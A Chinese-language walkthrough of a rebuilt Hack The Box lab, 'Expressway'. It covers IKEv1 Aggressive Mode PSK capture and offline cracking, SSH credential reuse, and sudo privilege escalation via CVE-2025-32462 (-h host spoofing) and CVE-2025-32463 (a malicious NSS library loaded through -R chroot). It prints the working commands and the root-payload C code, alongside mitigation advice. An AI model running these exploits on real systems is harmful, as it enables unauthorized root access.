# HTB Expressway — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与目标

Expressway 是一台以 Linux 网络服务和本地权限边界为核心的靶机。它没有 Web 应用入口；主要服务包括 SSH、IKEv1/IPsec 和 TFTP。不要因为目标开放了 UDP/500 就假设必须先建立 IPsec 隧道：本题的初始访问来自对 IKEv1 Aggressive Mode 交换的分析，而不是 VPN 隧道建立后的内网访问。

本重建使用 Debian 13 Trixie 容器、真实 strongSwan、tftpd-hpa、OpenSSH，以及从 sudo-project 上游固定提交编译的两份 sudo。原机观察到的是 Debian 14 系列系统和 OpenSSH 10.0p2；容器中的 SSH 包版本略有差异，这一差异不影响本题的凭据复用路径。IKE 守护进程的具体原版实现没有可靠证据，因此靶机使用真实 strongSwan 重建相同的协议行为，而不是伪造 UDP 响应。

目标服务可直接通过靶机 IP 访问 IKE、TFTP 和 SSH，无需攻击机配置 hosts 或 DNS。IKE 身份响应和 sudo 策略中出现的 `expressway.trytopwn.test`、`offramp.expressway.trytopwn.test` 是服务/授权配置中的主机名线索；后者不是第二台主机，也不需要映射到另一个地址。

本题有两个独立 Flag 阶段：普通 Linux 用户 `ike` 的 User Flag，以及容器 root 的 Root Flag。TFTP 中的 Cisco 配置和 Squid 历史日志提供额外枚举线索，不额外设置 Flag。容器 root 与宿主机 root 是不同的权限边界；靶机不依赖 Docker Socket、特权容器或宿主机挂载。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第一阶段：取得普通用户访问权限

### 从 UDP 服务识别 IKE

初始枚举不能只关注 TCP。对 UDP 进行扫描时，重点检查 UDP/500。IKE（Internet Key Exchange）用于协商 IPsec 安全关联；识别服务后，可以使用 `ike-scan` 检查对端支持的 IKE 版本与协商模式：

```bash
sudo nmap -sU -p 500,69 <TARGET_IP>
ike-scan <TARGET_IP>
ike-scan -A <TARGET_IP>
```

默认探测与 `-A` 的结果需要结合理解。这里的关键不是简单确认端口开放，而是确认目标会响应 IKEv1 Aggressive Mode。IKEv1 Main Mode 会在后续交换中保护身份信息；Aggressive Mode 则将身份与用于验证预共享密钥（Pre-Shared Key，PSK）的数据放在较早的交换中。被动观察者因此能够获知对端身份，并取得可供离线验证 PSK 猜测的数据。

目标的身份为：

```text
ID(Type=ID_USER_FQDN, Value=ike@expressway.trytopwn.test)
```

这说明对端使用的 IKE 身份与 Linux 账户名称 `ike` 有关联。它还不是 SSH 登录凭据，但为后续检查提供了明确线索。

### 捕获 PSK 验证数据并离线恢复

`ike-scan` 的 `--pskcrack` 选项可以将 Aggressive Mode 交换中与 PSK 验证有关的数据保存为文件：

```bash
ike-scan -A --pskcrack=ike.hash <TARGET_IP>
```

接下来可以对捕获的数据进行离线字典验证。靶机验收使用 Hashcat 的模式 5400：

```bash
hashcat -m 5400 -a 0 ike.hash /path/to/wordlist.txt
hashcat -m 5400 ike.hash --show
```

离线破解不需要继续向目标发送登录请求。每个候选口令都可以在本地与捕获到的验证数据比较；如果 PSK 强度足够高且随机性良好，字典攻击就不应轻易成功。本题的 PSK 属于弱口令，能够被字典恢复。

需要区分两个事实：Aggressive Mode 暴露的是可供离线验证的材料，而不是直接把 PSK 明文放进网络数据包；恢复口令依赖候选字典命中。靶机的验收脚本会从真实 IKE 交换生成捕获文件，再由 Hashcat 恢复口令，而不是预置一个伪造的 hash 输出。

### 验证凭据复用并通过 SSH 登录

取得 PSK 后，应检查它是否只用于 VPN 身份验证。目标上的 Linux 账户 `ike` 使用了相同口令，因此可以通过真实 OpenSSH 服务建立会话：

```bash
ssh ike@<TARGET_IP>
id
```

登录后的身份应为普通用户，而不是 root。该账户能够读取自己的 Flag：

```bash
cat /home/ike/user.txt
```

这一步体现的是凭据复用问题：IKE PSK 和 Linux 登录口令原本属于两个不同的认证边界，却被设置成相同值。即使 VPN PSK 只用于网络身份验证，一旦它能被离线恢复，影响就会扩展到 SSH 登录。

### 继续枚举 TFTP 与历史日志

取得普通用户访问后，还可以继续检查其他服务和本地文件。TFTP（Trivial File Transfer Protocol）没有内建认证机制；如果已知文件名且服务允许读取，就可以直接请求文件：

```bash
tftp <TARGET_IP> -c get ciscortr.cfg
```

文件中包含 Cisco IOS 路由器配置片段，例如 IKE 策略、IPsec 参数、网络接口和 VLAN 信息。它适合作为网络服务枚举练习，但公开资料中敏感口令已被遮盖，因此本重建不会猜测或补造这些密码，也不把 TFTP 作为额外取旗阶段。

目标还安装了 Squid，但运行时没有启动代理服务。历史访问日志仍然保留了一个曾被访问的主机名：

```bash
grep -r 'expressway' /var/log/squid/ 2>/dev/null
```

其中的 `offramp.expressway.trytopwn.test` 会在下一阶段发挥作用。这里应把“日志中出现某个主机名”视为枚举线索，而不是证明该主机当前在线或存在第二个网络节点。

### 阶段验证与防护

独立攻击容器的玩家侧验收会完成真实 IKE Aggressive Mode 捕获、离线 PSK 恢复、SSH 登录、UID 检查、User Flag 读取，以及 TFTP 文件传输。Flag 的比对使用版本化 Manifest，但实际取旗动作由攻击容器通过 SSH 执行，不通过容器内直接读取文件或查询数据库冒充玩家利用。

防护上，应避免使用带 PSK 的 IKEv1 Aggressive Mode；优先迁移到 IKEv2，并使用证书或高熵、唯一的预共享密钥。VPN 凭据不应与 Linux 用户口令复用。SSH 应使用独立凭据，按环境启用密钥认证并限制密码登录。若业务不需要 TFTP，应关闭服务；必须保留时也应限制网络访问，避免匿名读取内部网络配置。历史代理日志应按敏感运维数据保护，避免向低权限账户暴露不必要的内部主机名。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第二阶段：从普通用户提升到 root

### 识别两份 sudo 安装

在取得 `ike` 用户会话后，检查常见的本地权限提升入口，包括 SUID 程序、sudo 授权和可写配置。Expressway 上值得注意的是存在两份 sudo：

```bash
find / -perm -4000 -type f 2>/dev/null | grep '/sudo$'
/usr/bin/sudo
/usr/local/bin/sudo

/usr/bin/sudo --version
/usr/local/bin/sudo --version
sudo -l
```

两份程序的版本分别为 1.9.13p3 和 1.9.17。它们不是同一个发行包的两个软链接，而是两份独立安装的上游 sudo。检查版本时不能只运行 PATH 中的 `sudo`，因为 `secure_path` 和用户 PATH 可能使你只看到其中一份。

`ike` 在当前主机上没有常规的免密 sudo 授权。关键配置位于 sudoers 的主机规则：

```sudoers
Host_Alias SERVERS = expressway.trytopwn.test, offramp.expressway.trytopwn.test
Host_Alias PROD = expressway.trytopwn.test

ike SERVERS, !PROD = NOPASSWD:ALL
ike offramp.expressway.trytopwn.test = NOPASSWD:ALL
```

第一条用户规则允许 `ike` 在 `SERVERS` 中的主机执行免密命令，但同时用 `!PROD` 排除生产主机。当前容器名为 `expressway.trytopwn.test`，所以正常策略应拒绝该用户在当前主机上获得免密 root。相反，`offramp.expressway.trytopwn.test` 位于 `SERVERS` 中，却不属于 `PROD`，因此对应规则允许免密执行命令。后面那条显式 `offramp` 规则是源机配置中保留的冗余规则。

### CVE-2025-32462：主机参数与本地策略判断不一致

sudo 的 `-h` / `--host` 参数用于在列出权限时指定要查询的主机。在受影响版本中，主机参数也会影响命令授权时的主机匹配，导致本地用户能够指定一个并非当前主机的名称，并让 sudo 按另一台主机的规则作出决定。

因此，Squid 历史日志中的主机名并不是装饰信息。将它与 sudoers 的 `Host_Alias` 规则对应起来，就能解释为什么这个名字能够匹配免密规则：

```bash
sudo -h offramp.expressway.trytopwn.test id
sudo -h offramp.expressway.trytopwn.test -i
sudo -h offramp.expressway.trytopwn.test -n /bin/sh -c 'id -u; cat /root/root.txt'
```

实际命令仍在当前容器中执行；被伪造的是 sudo 用于授权判断的主机身份，而不是网络连接目标。若成功，`id` 会显示 UID 0。这个区别很重要：该漏洞不是通过 SSH 到达另一台主机，也不是把 `offramp` 解析成新的 IP，而是本地 sudo 对主机策略作出了错误的授权决定。

本重建中的两份 sudo 都保留了 CVE-2025-32462 所需的受影响行为。玩家侧验收分别调用 `/usr/bin/sudo` 和 `/usr/local/bin/sudo`，检查它们在当前主机上仍被拒绝、在指定主机策略下能执行命令，并验证命令以 root 身份读取同一枚 Root Flag。

### CVE-2025-32463：chroot 目录影响 NSS 模块加载

第二条路径使用 `/usr/local/bin/sudo` 1.9.17。这个版本还受到 CVE-2025-32463 影响。该漏洞与 sudo 的 `-R` / `--chroot` 选项有关：sudo 在完成安全策略检查之前，就会在用户指定的目录环境中处理路径和名称服务配置。攻击者可以控制该目录中的 `/etc/nsswitch.conf`，诱使进程加载非预期的 NSS 共享库。

NSS（Name Service Switch）负责决定系统如何查询用户、组、主机名等信息。例如，`passwd: files` 表示用户信息从本地文件读取。glibc 会根据配置中的数据源名称加载相应的 `libnss_*.so.2` 模块。如果攻击者把数据源名称改成自定义值，就可能诱导 NSS 在名称查询过程中加载攻击者准备的共享对象。

在本题的验证环境中，攻击者在自己可写的临时目录中准备一个伪造根目录：

```text
newroot/
└── etc/
    └── nsswitch.conf
libnss_/
└── ttp.so.2
```

其中的 `nsswitch.conf` 将 passwd 数据源指向自定义模块名称：

```text
passwd: /ttp
```

glibc 会尝试加载相应的 `libnss_/ttp.so.2`。当共享库被加载时，它的初始化函数会在 sudo 仍以 root 权限处理策略的阶段执行。测试用模块会建立一个受控的 root 证明文件，用来验证是否确实跨越了权限边界；它不是靶机运行时预置的 Flag 读取接口。对应的核心结构可以简化为：

```c
#include <unistd.h>

void expressway_root_proof(void) {
    setreuid(0, 0);
    setregid(0, 0);
    chdir("/");
    execl("/bin/bash", "/bin/bash", "-c",
          "cat /root/root.txt > /tmp/expressway-root-proof",
          (char *)NULL);
}
```

将该代码编译为 `libnss_/ttp.so.2`，并通过链接器的初始化函数选项指定 `expressway_root_proof`。当 sudo 处理用户控制的 NSS 配置并加载该模块时，初始化函数就会运行。实际验收脚本还会将输出写入受控证明文件，并由攻击容器读取验证。

触发动作是：

```bash
sudo -R newroot true
```

在 1.9.17 中，NSS 模块加载发生在安全策略完全拒绝该操作之前，因此即使 `ike` 没有被授予使用任意 chroot 目录的权限，恶意模块仍有机会以 root 权限执行。1.9.13p3 早于这段易受攻击的 chroot 处理逻辑，不应触发同样行为。

玩家侧测试会把两份 sudo 分别作为正、负对照：`/usr/bin/sudo` 1.9.13p3 不应生成 root 证明文件；`/usr/local/bin/sudo` 1.9.17 应触发 NSS 模块并取得与 Root Flag 一致的证明。这样能够验证版本边界，而不是只检查某个 PoC 是否返回了成功状态。

### 两条路径的关系与修复

CVE-2025-32462 和 CVE-2025-32463 是两种不同的 sudo 本地提权缺陷。前者利用主机参数影响主机规则匹配；后者利用 chroot 期间对用户可控 NSS 配置的处理。它们在本靶机中是通往同一权限目标的替代路径，不代表存在两枚不同的 Root Flag。

修复 CVE-2025-32462 应升级到包含修复的 sudo 版本（上游修复版本为 1.9.17p1），并审查是否真的需要在共享 sudoers 中保留跨主机规则。主机专属授权应尽量按主机分离、限制到最小命令集合，并避免让普通用户通过可控参数改变授权判断所依据的主机身份。

修复 CVE-2025-32463 同样应升级到修复版本。不要允许低权限用户将任意目录作为 sudo 的 chroot 根目录；如业务确实需要 chroot，应使用管理员控制的只读目录，并确保其中的 NSS 配置和共享库不能被普通用户修改。仅检查 sudoers 中是否存在显式 `-R` 授权并不足以替代升级，因为漏洞发生在策略处理过程中。

本 Lab 的最终玩家侧验收由独立攻击容器执行：IKE 捕获和离线恢复、SSH 凭据复用、User Flag、TFTP、两份 sudo 的 CVE-2025-32462 路径，以及 1.9.17 的 CVE-2025-32463 路径均通过。服务 smoke 另行检查镜像构建、健康状态、监听端口、sudo 版本和文件权限。工程 CI 对 Flag 的直接检查仅用于验证初始化数据与权限，不作为玩家侧利用证据。

参考资料：

- [HTB Expressway — 0xdf write-up](https://0xdf.gitlab.io/2026/03/07/htb-expressway.html)
- [CVE-2025-32462 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-32462)
- [CVE-2025-32463 — NVD](https://nvd.nist.gov/vuln/detail/CVE-2025-32463)
- [CVE-2025-32463 — sudo upstream advisory](https://www.sudo.ws/security/advisories/chroot_bug/)
- [IKEv1 — RFC 2409](https://www.rfc-editor.org/rfc/rfc2409)
<!-- TTP-WRITEUP:STAGE:END root-flag -->
